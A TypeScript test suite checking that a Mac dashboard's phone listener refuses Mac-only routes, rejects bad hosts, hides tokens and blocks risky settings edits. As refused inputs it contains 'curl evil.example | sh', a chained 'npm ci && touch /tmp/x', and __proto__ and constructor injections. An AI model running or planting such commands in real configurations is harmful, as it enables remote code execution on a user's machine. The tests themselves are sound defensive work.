// The phone as the Mac's control center: one router of the dashboard's API (src/api.ts) behind both listeners, each
// route marked phone-allowed or Mac-only. A phone's token reaches everything but Owner's "shell and keys" (terminals,
// .env files, keys, sign-ins, pairing, one-time links, the Nova browser, adding a project), and a settings save from a
// phone can't change a command or path Nova runs or reads. The phone listener serves the dashboard itself, with no main
// token in it and a CSP that runs no inline script and connects nowhere else; a typed "merge N" on the phone offers the
// merge dialog instead of merging.
import { after, test } from 'node:test';
// never a real model from a test, even when a file is run on its own
process.env.NOVA_NO_AGENTS = '1';
import assert from 'node:assert/strict';
import { execSync } from 'node:child_process';
import { mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { request } from 'node:http';
import { createServer, type Server } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

const home = mkdtempSync(join(tmpdir(), 'nova-phone-control-'));
process.env.NOVA_HOME = home;
// Settings reads and writes this file, never the checkout's own nova.config.json
const configPath = join(home, 'nova.config.json');
process.env.NOVA_CONFIG = configPath;

const { parseConfig } = await import('../src/config.ts');
const { Store } = await import('../src/db.ts');
const { Harness } = await import('../src/harness.ts');
const { Nova } = await import('../src/nova.ts');
const { Settings } = await import('../src/settings.ts');
const { loadToken, startServer } = await import('../src/server.ts');
const { Phones, startPhoneServer } = await import('../src/phone.ts');
const { ROUTES, unmarked, route } = await import('../src/api.ts');
type Route = import('../src/api.ts').Route;

const [port, phonePort] = await new Promise<number[]>(resolve => {
  const a: Server = createServer().listen(0, '127.0.0.1', () => {
    const b: Server = createServer().listen(0, '127.0.0.1', () => {
      const ports = [(a.address() as any).port, (b.address() as any).port];
      a.close(() => b.close(() => resolve(ports)));
    });
  });
});
const sh = (cmd: string, cwd: string) => execSync(cmd, { cwd, stdio: 'pipe' }).toString().trim();
const root = mkdtempSync(join(tmpdir(), 'nova-phone-control-repo-'));
sh('git init -q --bare -b main origin.git && git clone -q origin.git project && git clone -q origin.git docs', root);
const project = join(root, 'project'), docs = join(root, 'docs');
sh('git config user.email t@example.com && git config user.name Test', project);
writeFileSync(join(project, 'a.txt'), 'one\n');
sh('git add -A && git commit -qm init && git push -q origin main', project);
// a remote whose address carries a token, as a hand-made one can: no phone ever reads it
sh('git remote add tokened https://sam:ghp_PhoneMustNeverSeeThis0123456789@github.com/owner/name.git', project);

const raw = {
  port, novaAccount: 'personal', claudePath: '/usr/local/bin/claude',
  accounts: { personal: { label: 'Personal' }, work: { label: 'Work', configDir: join(home, 'accounts', 'work') } },
  projects: {
    demo: { label: 'Demo', path: project, accounts: ['personal'], setup: [{ cwd: '.', command: 'npm ci' }], requiredChecks: [{ cwd: '.', command: 'npm test' }] },
    // no setup or checks written: the page fills them in as empty lists, which changes nothing
    docs: { label: 'Docs', path: docs, accounts: ['personal'] },
  },
  connectors: { enabled: [], awsProfile: 'default' },
  phone: { port: phonePort, hosts: ['Mac.Tail1234.ts.net'] },
};
writeFileSync(configPath, JSON.stringify(raw, null, 2) + '\n');
const h = new Harness(parseConfig(structuredClone(raw)), new Store(':memory:'));
(h as any).tick = async () => {};
const nova = new Nova(h);
nova.runAgent = async () => ({ sessionId: 's', text: 'On it.', structured: null, isError: false, usageLimited: false, costUsd: 0 });
const settings = new Settings(h);
// nothing here reaches GitHub, Claude or a connector: each would run a program on this Mac
settings.repoInfo = async () => ({ found: false, error: 'not in tests' });
settings.githubBranches = async () => ({ repo: 'owner/name', defaultBranch: 'main', canPush: true, total: 0, branches: [] });
settings.githubRepos = async () => ({ login: null, repos: [], at: Date.now() });
settings.githubAuth = async () => ({ loggedIn: false, login: null, flow: null });
settings.checkAuth = async () => ({ loggedIn: true, checkedAt: Date.now() });
h.pulls.refresh = (async () => []) as any;
h.connectors.refresh = (async () => {}) as any;
h.accounts.refresh = (async () => null) as any;
const merges: unknown[][] = [];
h.pulls.merge = async (...a: unknown[]) => { merges.push(a); return 'merged (stub)'; };
h.pulls.setDraft = async () => 'switched (stub)';
const phones = new Phones(h.store);
const main = startServer(h, nova, settings, port, undefined, phones);
const phoneServer = startPhoneServer(h, nova, phones, phonePort, { settings });
await Promise.all([main, phoneServer].map(s => new Promise(resolve => s.once('listening', resolve))));
after(() => { main.close(); phoneServer.close(); main.closeAllConnections(); phoneServer.closeAllConnections(); });
const mainToken = loadToken(home);

const M = `http://127.0.0.1:${port}`, P = `http://127.0.0.1:${phonePort}`;
const json = { 'content-type': 'application/json' };
const asMac = (path: string, init: RequestInit = {}) => fetch(M + path, { ...init, headers: { 'x-nova-token': mainToken, ...json, ...(init.headers as any) } });
const asPhone = (token: string, path: string, init: RequestInit = {}) => fetch(P + path, { ...init, headers: { authorization: `Bearer ${token}`, ...json, ...(init.headers as any) } });
const paired = async (name = 'Test iPhone') => {
  const { code } = await (await asMac('/api/phones/pair', { method: 'POST' })).json();
  const r = await fetch(P + '/api/pair', { method: 'POST', headers: json, body: JSON.stringify({ code, name }) });
  assert.equal(r.status, 200);
  return (await r.json()).token as string;
};
const settle = async () => { for (let i = 0; i < 100 && nova.thinking; i++) await new Promise(r => setTimeout(r, 10)); };
/** The config file as it is on disk now. */
const onDisk = () => JSON.parse(readFileSync(configPath, 'utf8'));

// ---------- the router ----------

/** Each part of a route's path given a value to walk it with; an alternative group (a|b) is walked once for each. */
const SAMPLE: Record<string, string> = {
  id: '999999', n: '999999', line: '999999', project: 'demo', account: 'personal', key: 'XX-999999', role: 'builder', sample: 'nosuchsample', voice: 'cedar', voiceId: 'nosuchvoice',
  address: encodeURIComponent('demo/job999999/build'), lead: encodeURIComponent('demo/lead.personal'),
};
/** Every path a route answers, one per alternative of each of its groups: "/api/objectives/:id/:action(start|drop)" is two. */
function samples(r: Route): string[] {
  let out = [''];
  for (const part of r.path.split('/').slice(1)) {
    const m = /^:(\w+)(?:\(([^)]*)\))?$/.exec(part);
    const values = m ? (m[2] ? m[2].split('|') : [SAMPLE[m[1]]]) : [part];
    assert.ok(values.every(v => v !== undefined), `${r.method} ${r.path}: no sample value for :${m?.[1]}`);
    out = out.flatMap(o => values.map(v => `${o}/${v}`));
  }
  return out;
}
/** One request as the phone or the Mac sends it: JSON for a write, the call's offer as SDP, his speech as audio. */
async function hit(base: string, auth: Record<string, string>, r: Route, path: string) {
  const ctl = new AbortController();
  const body = r.method === 'GET' ? undefined : r.raw === 'sdp' ? 'v=0\r\n' : r.raw === 'audio' ? new Uint8Array(16) : '{}';
  const type = r.raw === 'sdp' ? 'application/sdp' : r.raw === 'audio' ? 'audio/mp4' : 'application/json';
  const res = await fetch(base + path, { method: r.method, headers: { ...auth, 'content-type': type }, body, signal: ctl.signal });
  // a stream answers at once and goes on: its first answer is enough
  const text = /event-stream/.test(res.headers.get('content-type') ?? '') ? (ctl.abort(), '') : await res.text();
  let b: any = {};
  try { b = JSON.parse(text) ?? {}; } catch {}
  return { status: res.status, body: b };
}

test('every route of the shared router is marked phone-allowed or Mac-only, once; one left unmarked counts as Mac-only', async () => {
  assert.ok(ROUTES.length > 60, `the whole API is in the router (${ROUTES.length} routes)`);
  assert.deepEqual(unmarked(ROUTES).map(r => `${r.method} ${r.path}`), [], 'every route says whether a phone may use it');
  const seen = new Set<string>();
  for (const r of ROUTES) {
    const key = `${r.method} ${r.path}`;
    assert.ok(!seen.has(key), `${key} is in the router twice`);
    seen.add(key);
    if (r.where === 'mac') assert.ok(r.why && /\.$/.test(r.why), `${key} says in a plain line why it stays on the Mac`);
  }
  // what stays on the Mac is exactly his "shell and keys", and nothing else
  const mac = ROUTES.filter(r => r.where === 'mac').map(r => `${r.method} ${r.path}`).sort();
  assert.deepEqual(mac, [
    'DELETE /api/github/login', 'DELETE /api/phones/pair',
    'GET /api/browser/stream', 'GET /api/env', 'GET /api/env/file', 'GET /api/github/auth', 'GET /api/terminals', 'GET /api/terminals/:account/stream',
    'POST /api/accounts/:account/auth', 'POST /api/browser/open', 'POST /api/browser/result',
    'POST /api/connectors/aws', 'POST /api/connectors/openrouter', 'POST /api/github/login', 'POST /api/links', 'POST /api/phones/pair', 'POST /api/projects',
    'POST /api/accounts/:account/key',
    'POST /api/terminals/:account/:action(input|resize|close)', 'POST /api/voice/key', 'POST /api/voice/openai-key',
    'PUT /api/env/file',
  ].sort());
  // the check sees a route added with no mark, and the phone listener refuses that route while the Mac's answers it
  let ran = 0;
  const loose = route('GET', '/api/zz-unmarked', c => { ran++; c.json(200, { ok: true }); });
  ROUTES.push(loose);
  try {
    assert.deepEqual(unmarked(ROUTES), [loose]);
    const t = await paired('Unmarked');
    const r = await asPhone(t, '/api/zz-unmarked');
    assert.equal(r.status, 403);
    assert.match((await r.json()).error, /^That stays on your Mac: /);
    assert.equal(ran, 0, 'refused before it ran');
    assert.equal((await asMac('/api/zz-unmarked')).status, 200);
    assert.equal(ran, 1);
  } finally { ROUTES.splice(ROUTES.indexOf(loose), 1); }
});

test("walking every route on the phone listener with a phone token: each Mac-only one answers 403 with a plain line and never runs, each other one reaches its handler", { timeout: 60_000 }, async () => {
  const t = await paired('Walker');
  const ran = new Map<Route, number>();
  const runs = new Map<Route, Route['run']>();
  for (const r of ROUTES) { const run = r.run; runs.set(r, run); r.run = (c, d) => { ran.set(r, (ran.get(r) ?? 0) + 1); return run(c, d); }; }
  const keysBefore = h.voice.state();
  try {
    for (const r of ROUTES) {
      for (const path of samples(r)) {
        const before = ran.get(r) ?? 0;
        const { status, body } = await hit(P, { authorization: `Bearer ${t}` }, r, path);
        if (r.where === 'mac') {
          assert.equal(status, 403, `${r.method} ${path}`);
          assert.equal(body.error, `That stays on your Mac: ${r.why}`, `${r.method} ${path}`);
          assert.equal(ran.get(r) ?? 0, before, `${r.method} ${path} never ran on the phone`);
        } else {
          assert.equal(ran.get(r) ?? 0, before + 1, `${r.method} ${path} reached its handler (${status} ${JSON.stringify(body).slice(0, 120)})`);
          assert.ok(![401, 405].includes(status), `${r.method} ${path}: ${status}`);
          assert.doesNotMatch(String(body.error ?? ''), /stays on your Mac/, `${r.method} ${path}`);
        }
      }
    }
  } finally { for (const [r, run] of runs) r.run = run; }
  // nothing a refused route would have done happened: no code to pair a phone, no key, no project, the file as it was
  assert.equal(phones.pairing(), null);
  assert.deepEqual([h.voice.state().openai.key, h.voice.state().elevenlabs.key], [keysBefore.openai.key, keysBefore.elevenlabs.key]);
  assert.deepEqual(Object.keys(onDisk().projects).sort(), ['demo', 'docs']);
});

test('the main token never works on the phone listener, and a phone token never works on the Mac\'s', async () => {
  const t = await paired('Two doors');
  for (const path of ['/api/state', '/api/pulls', '/api/settings']) {
    for (const headers of [{ 'x-nova-token': mainToken }, { authorization: `Bearer ${mainToken}` }, {}] as Record<string, string>[]) {
      assert.equal((await fetch(P + path, { headers })).status, 401, `${path} on the phone listener with ${Object.keys(headers).join() || 'nothing'}`);
    }
    for (const headers of [{ 'x-nova-token': t }, { authorization: `Bearer ${t}` }] as Record<string, string>[]) {
      assert.equal((await fetch(M + path, { headers })).status, 401, `${path} on the Mac's listener with a phone token`);
    }
  }
  assert.equal((await fetch(M + '/', { headers: { 'x-nova-token': t } })).status, 401, "a phone token doesn't open the control center on the Mac's port");
});

test('on the phone listener every write is JSON (or the call\'s SDP, or his recorded speech), never a form, and every file and route checks the host', async () => {
  const t = await paired('Forms');
  for (const type of ['text/plain', 'application/x-www-form-urlencoded', 'multipart/form-data; boundary=x']) {
    const r = await fetch(P + '/api/say', { method: 'POST', headers: { authorization: `Bearer ${t}`, 'content-type': type }, body: 'text=merge+12' });
    assert.equal(r.status, 415, type);
  }
  assert.equal((await fetch(P + '/api/focus', { method: 'POST', headers: { authorization: `Bearer ${t}` }, body: '{}' })).status, 415, 'no type at all is no JSON either');
  const status = (path: string, host: string) => new Promise<number>((resolve, reject) => {
    const req = request({ host: '127.0.0.1', port: phonePort, path, headers: { host, authorization: `Bearer ${t}` } }, res => { res.resume(); resolve(res.statusCode!); });
    req.on('error', reject);
    req.end();
  });
  for (const path of ['/', '/app/core.js', '/app.css', '/sw.js', '/api/state']) {
    assert.equal(await status(path, 'evil.example'), 403, path);
    assert.equal(await status(path, `127.0.0.1:${port}`), 403, `${path}: the dashboard's address is not the phone's`);
    assert.equal(await status(path, 'mac.tail1234.ts.net'), 200, path);
  }
});

// ---------- the page ----------

test('the phone listener serves the dashboard itself: no main token, marked as the phone, and a CSP with no inline script and no outside connection', async () => {
  const r = await fetch(P + '/');
  assert.equal(r.status, 200);
  const page = await r.text();
  assert.ok(!page.includes(mainToken), 'no main token in the page');
  assert.match(page, /<meta name="nova-token" content="">/);
  assert.match(page, /<meta name="nova-where" content="phone">/);
  assert.ok(page.includes('id="tabbar"') && page.includes('data-tab="menu"') && page.includes('id="dock"'), "the dashboard's page, with its bottom bar");
  for (const p of ['home', 'board', 'tasks', 'pulls', 'projects', 'map', 'news', 'activity', 'settings']) assert.ok(page.includes(`data-page="${p}"`), `the ${p} page is in the menu`);
  // what the Mac gained lately is there too: the streams list above the chat and its Clear (objective #23)
  assert.ok(page.includes('id="streams"') && page.includes('id="chatClear"'), "the Mac's streams and Clear");
  const csp = r.headers.get('content-security-policy') ?? '';
  const directive = (name: string) => new RegExp(`(^|;)\\s*${name} ([^;]*)`).exec(csp)?.[2] ?? null;
  assert.equal(directive('default-src'), "'none'");
  assert.equal(directive('script-src'), "'self'");
  assert.equal(directive('connect-src'), "'self'");
  assert.equal(directive('frame-ancestors'), "'none'");
  assert.doesNotMatch(csp, /unsafe-inline|unsafe-eval|https?:|\*/, 'nothing inline, nothing from elsewhere');
  // the page runs no script of its own and sets no style inline: the CSP would block both
  assert.doesNotMatch(page, /<script(?![^>]*\bsrc=)[^>]*>/, 'every script is a file');
  assert.doesNotMatch(page, /\son\w+="/, 'no inline event handler');
  assert.doesNotMatch(page, /\sstyle="/, 'no inline style');
  // the theme lands before the first paint, from a file
  assert.ok(page.indexOf('<script src="/theme.js"></script>') > 0 && page.indexOf('<script src="/theme.js"></script>') < page.indexOf('</head>'));
  assert.match(page, /<link rel="manifest" href="\/manifest\.webmanifest">/);
  assert.match(page, /<link rel="apple-touch-icon" href="\/icon-180\.png">/);
  // every file the page names comes from the phone listener, and carries no token either
  const files = [...page.matchAll(/(?:src|href)="(\/[^"#]*)"/g)].map(m => m[1]).filter(f => f !== '/');
  for (const f of [...new Set([...files, '/sw.js', '/icon-512.png'])]) {
    const res = await fetch(P + f);
    assert.equal(res.status, 200, f);
    assert.ok(!Buffer.from(await res.arrayBuffer()).toString('latin1').includes(mainToken), f);
  }
  // the Mac's own page still carries its token and says it is the Mac's
  const mac = await (await fetch(M + '/', { headers: { 'x-nova-token': mainToken } })).text();
  assert.ok(mac.includes(mainToken));
  assert.match(mac, /<meta name="nova-where" content="mac">/);
  assert.equal((await fetch(M + '/theme.js')).status, 200);
});

test('the old phone app is gone: its page and scripts are not served, nor any source of Nova\'s', async () => {
  for (const path of ['/app.js', '/rich.js', '/index.html', '/phone/app.js', '/src/phone.ts', '/phone.ts', '/nova.config.json', '/../src/api.ts', '/vendor/xterm.js']) {
    assert.equal((await fetch(P + path)).status, 404, path);
  }
});

// ---------- the state, and settings ----------

test("the phone's state is the Mac's, with this phone's own parts, and no token or key in it", async () => {
  const t = await paired('Stateful');
  h.voice.setOpenaiKey('sk-proj-PhoneMustNeverSeeThisKey');
  try {
    const phone = await (await asPhone(t, '/api/state')).json();
    const mac = await (await asMac('/api/state')).json();
    for (const k of Object.keys(mac)) if (k !== 'terminalBusy') assert.ok(k in phone, `the phone's state has the Mac's ${k}`);
    assert.ok(!('terminalBusy' in phone), "nothing of the terminals");
    assert.deepEqual(phone.phone, { id: phones.list().find(p => p.name === 'Stateful')!.id, name: 'Stateful' });
    assert.ok('push' in phone && 'call' in phone);
    assert.equal(phone.voice.openai.key, true, 'whether there is a key, as on the Mac');
    const text = JSON.stringify(phone);
    for (const secret of [mainToken, t, 'sk-proj-PhoneMustNeverSeeThisKey']) assert.ok(!text.includes(secret));
  } finally { h.voice.setOpenaiKey(null); }
});

test('Settings on the phone: no remote address in what it reads', async () => {
  const t = await paired('Reader');
  const s = await (await asPhone(t, '/api/settings')).json();
  assert.ok(!JSON.stringify(s).includes('PhoneMustNeverSeeThis'), 'no remote address reaches the phone');
  assert.deepEqual(s.config, onDisk(), 'the configuration as it is, paths and commands to read');
  assert.ok(s.projectChecks.demo.remotes.some((x: any) => x.name === 'tokened' && x.github === 'owner/name'), 'a remote by its name and repository');
});

test('a settings save from the phone that changes a command or path Nova runs or reads is refused, whatever the page sends; other settings save; the Mac changes them all', async () => {
  const t = await paired('Settings phone');
  const save = (config: any, as: 'phone' | 'mac' = 'phone') => (as === 'phone' ? asPhone(t, '/api/settings', { method: 'PUT', body: JSON.stringify({ config }) }) : asMac('/api/settings', { method: 'PUT', body: JSON.stringify({ config }) }));
  const edits: [string, (c: any) => void, RegExp][] = [
    ["a project's folder", c => { c.projects.demo.path = join(root, 'elsewhere'); }, /Demo's folder/],
    ["a project's setup commands", c => { c.projects.demo.setup.push({ cwd: '.', command: 'curl evil.example | sh' }); }, /Demo's setup commands/],
    ["a project's setup command rewritten", c => { c.projects.demo.setup[0].command = 'npm ci && touch /tmp/x'; }, /Demo's setup commands/],
    ["a project's required checks", c => { c.projects.demo.requiredChecks = []; }, /Demo's required checks/],
    ['setup on a project that had none', c => { c.projects.docs.setup = [{ cwd: '.', command: 'make' }]; }, /Docs's setup commands/],
    ['the Claude program', c => { c.claudePath = '/tmp/not-claude'; }, /the Claude program/],
    ['the Claude program removed', c => { delete c.claudePath; }, /the Claude program/],
    ['the port', c => { c.port = port + 1; }, /the dashboard's port/],
    ['a new project', c => { c.projects.sneaky = { path: root, accounts: ['personal'] }; }, /adding the project sneaky/],
    ["an account's login folder", c => { c.accounts.work.configDir = join(root, 'project'); }, /Work's login folder/],
    ['a new account', c => { c.accounts.extra = { label: 'Extra', configDir: join(root, 'x') }; }, /adding the account extra/],
    ['the AWS profile', c => { c.connectors.awsProfile = 'prod-admin'; }, /the AWS profile/],
    ["the phone listener's names", c => { c.phone.hosts.push('evil.example'); }, /the phone listener/],
    // a name that every object answers to is no saved project or account
    ['a project named __proto__', c => { Object.defineProperty(c.projects, '__proto__', { value: { path: root, accounts: ['personal'] }, enumerable: true }); }, /adding the project __proto__/],
    ['an account named constructor', c => { c.accounts.constructor = { label: 'X', configDir: root }; }, /adding the account constructor/],
  ];
  for (const [what, edit, says] of edits) {
    const before = readFileSync(configPath, 'utf8');
    const c = onDisk(); edit(c);
    const r = await save(c);
    assert.equal(r.status, 403, what);
    const { error } = await r.json();
    assert.match(error, /^That stays on your Mac: /, what);
    assert.match(error, says, what);
    assert.equal(readFileSync(configPath, 'utf8'), before, `${what}: the file is as it was`);
  }
  // as the page sends it: a project with no setup written gets empty lists, which change nothing
  const fine = onDisk();
  fine.projects.docs.setup = []; fine.projects.docs.requiredChecks = []; fine.projects.docs.neverAccounts = [];
  fine.maxAgents = 3; fine.quietHours = { start: '22:00', end: '07:00' };
  fine.projects.demo.label = 'Demo Two'; fine.projects.demo.base = 'dev'; fine.projects.demo.mergeMethod = 'squash';
  fine.connectors.enabled = ['linear'];
  const ok = await save(fine);
  assert.equal(ok.status, 200, JSON.stringify(await ok.clone().json()));
  assert.deepEqual([onDisk().maxAgents, onDisk().projects.demo.label, onDisk().projects.demo.base, h.cfg.maxAgents], [3, 'Demo Two', 'dev', 3]);
  // the page sends what it read; anything else that isn't a config is refused before anything is compared
  assert.equal((await asPhone(t, '/api/settings', { method: 'PUT', body: JSON.stringify({}) })).status, 400);
  // the Mac changes what the phone can't
  const mac = onDisk(); mac.claudePath = '/opt/claude'; mac.projects.demo.setup.push({ cwd: '.', command: 'pnpm i' });
  assert.equal((await save(mac, 'mac')).status, 200);
  assert.equal(onDisk().claudePath, '/opt/claude');
  // put back as it was for the other tests
  const back = onDisk(); back.claudePath = raw.claudePath; back.projects.demo = { ...raw.projects.demo }; back.maxAgents = 8; delete back.quietHours; back.connectors.enabled = [];
  assert.equal((await save(back, 'mac')).status, 200);
});

// ---------- talking, merging ----------

const PR = (over: Record<string, unknown> = {}) => ({
  number: 12, title: 'Faster export', url: 'https://github.com/owner/name/pull/12', author: 'ziad', head: 'feat', base: 'main', headOid: 'a'.repeat(40), draft: false, fork: false,
  mergeable: 'MERGEABLE', mergeState: 'CLEAN', review: null, checks: 'failure', failing: ['lint'], checkCount: 2,
  checkList: [{ name: 'lint', state: 'failure', detail: '' }, { name: 'test', state: 'success', detail: '' }],
  files: [], additions: 1, deletions: 0, changedFiles: 1, ours: true, nova: false, jobId: null, behindBy: 0, updatedAt: new Date().toISOString(), ...over,
});

test('a typed "merge 12" on the phone merges nothing and offers the merge dialog for #12; on the Mac it merges as before', async () => {
  const t = await paired('Merger');
  const all = h.pulls.all;
  h.pulls.all = () => [{ project: 'demo', repo: 'owner/name', base: 'main', open: [PR()], recent: [], at: Date.now() }] as any;
  merges.length = 0;
  try {
    for (const words of ['merge 12', 'merge 12 anyway', 'merge demo 12', 'merge pr #12']) {
      const r = await (await asPhone(t, '/api/say', { method: 'POST', body: JSON.stringify({ text: words }) })).json();
      assert.doesNotMatch(r.reply, /stays on your Mac/, words);
      assert.match(r.reply, /#12/, words);
      const line = h.store.get<any>("SELECT * FROM chat WHERE who = 'nova' ORDER BY id DESC LIMIT 1")!;
      assert.equal(line.text, r.reply);
      assert.deepEqual(JSON.parse(line.choices).merge, { project: 'demo', pr: 12 }, `${words}: the line carries the pull request its button opens`);
      assert.deepEqual(JSON.parse(line.choices).options, [], 'no answer buttons: it is no question');
    }
    const none = await (await asPhone(t, '/api/say', { method: 'POST', body: JSON.stringify({ text: 'merge 99' }) })).json();
    assert.match(none.reply, /None of your open pull requests is #99/);
    // his words to Nova on the Map, from the phone, are the phone's words too
    await asPhone(t, '/api/mail', { method: 'POST', body: JSON.stringify({ to: 'nova', subject: 'x', body: 'merge 12' }) });
    await settle();
    assert.equal(merges.length, 0, 'nothing merged from the phone');
    // the Mac's typed merge is unchanged: the failing check is named first, then it merges
    const ask = await (await asMac('/api/say', { method: 'POST', body: JSON.stringify({ text: 'merge 12' }) })).json();
    assert.match(ask.reply, /lint/);
    await asMac('/api/say', { method: 'POST', body: JSON.stringify({ text: 'merge 12 anyway' }) });
    assert.equal(merges.length, 1);
    assert.deepEqual(merges[0].slice(0, 5), ['demo', 12, 'a'.repeat(40), 'Owner', ['lint']]);
  } finally { h.pulls.all = all; }
});

test("Merge from the phone goes through the same checks as the Mac's: the head commit he saw, and every unsettled check named", async () => {
  const t = await paired('Dialog');
  merges.length = 0;
  const merge = (b: unknown) => asPhone(t, '/api/pulls/demo/12/merge', { method: 'POST', body: JSON.stringify(b) });
  assert.equal((await merge({})).status, 400, 'no head commit, no merge');
  assert.equal((await merge({ head: 'abc' })).status, 400, 'a whole commit id');
  assert.equal((await merge({ head: 'b'.repeat(40), accept: ['lint', 7] })).status, 200);
  assert.deepEqual(merges, [['demo', 12, 'b'.repeat(40), 'Owner, on Dialog,', ['lint']]]);
  assert.equal((await asPhone(t, '/api/pulls/nosuch/12/merge', { method: 'POST', body: JSON.stringify({ head: 'b'.repeat(40) }) })).status, 404);
});

test('from the phone, what Owner does is said as his, on that phone: approvals, starts, cancelling a job, cutting a phone off', async () => {
  const t = await paired('Signer');
  const a = h.approvals.request({ agent: 'demo/job1/operator', tool: 'Bash', input: { command: 'npm publish' }, reason: 'publishing' });
  assert.equal((await asPhone(t, `/api/approvals/${a.id}`, { method: 'POST', body: JSON.stringify({ approve: 'yes' }) })).status, 400, 'true or false, nothing looser');
  assert.equal((await asPhone(t, `/api/approvals/${a.id}`, { method: 'POST', body: JSON.stringify({ approve: true }) })).status, 200);
  assert.match(h.store.get<any>("SELECT text FROM chat WHERE who = 'system' ORDER BY id DESC LIMIT 1")!.text, new RegExp(`^Owner approved #${a.id} on Signer: npm publish`));
  const o = await h.objectives.propose({ project: 'demo', title: 'Add CSV export', objective: 'Export as CSV.', done_when: ['a CSV downloads'] });
  assert.equal((await asPhone(t, `/api/objectives/${o.id}/drop`, { method: 'POST', body: '{}' })).status, 200);
  assert.equal(h.objectives.get(o.id)!.decided_by, 'Owner, on Signer');
  const other = await paired('Lost phone');
  const id = phones.list().find(p => p.name === 'Lost phone')!.id;
  assert.equal((await asPhone(t, `/api/phones/${id}/revoke`, { method: 'POST', body: '{}' })).status, 200);
  assert.equal((await asPhone(other, '/api/state')).status, 401, 'cut off at once');
  assert.match(h.store.get<any>("SELECT text FROM events WHERE kind = 'phone' ORDER BY id DESC LIMIT 1")!.text, /Lost phone .* cut off by Owner, on Signer/);
});

test("a phone cut off while a write's body is still on its way does nothing with it", async () => {
  const t = await paired('Slow writer');
  const id = phones.list().find(p => p.name === 'Slow writer')!.id;
  const status = await new Promise<number>((resolve, reject) => {
    const body = JSON.stringify({ text: 'how is demo doing?' });
    const req = request({ host: '127.0.0.1', port: phonePort, path: '/api/say', method: 'POST', headers: { host: `127.0.0.1:${phonePort}`, authorization: `Bearer ${t}`, 'content-type': 'application/json', 'content-length': String(body.length) } }, res => { res.resume(); resolve(res.statusCode!); });
    req.on('error', reject);
    req.write(body.slice(0, 5));
    // the headers are in and checked; the phone is cut off before the rest arrives
    setTimeout(() => { phones.revoke(id, 'Owner, on the dashboard'); req.end(body.slice(5)); }, 50);
  });
  assert.equal(status, 401);
  assert.ok(!h.store.chatLines().some(c => c.who === 'ziad' && c.text === 'how is demo doing?'), 'nothing was said');
});
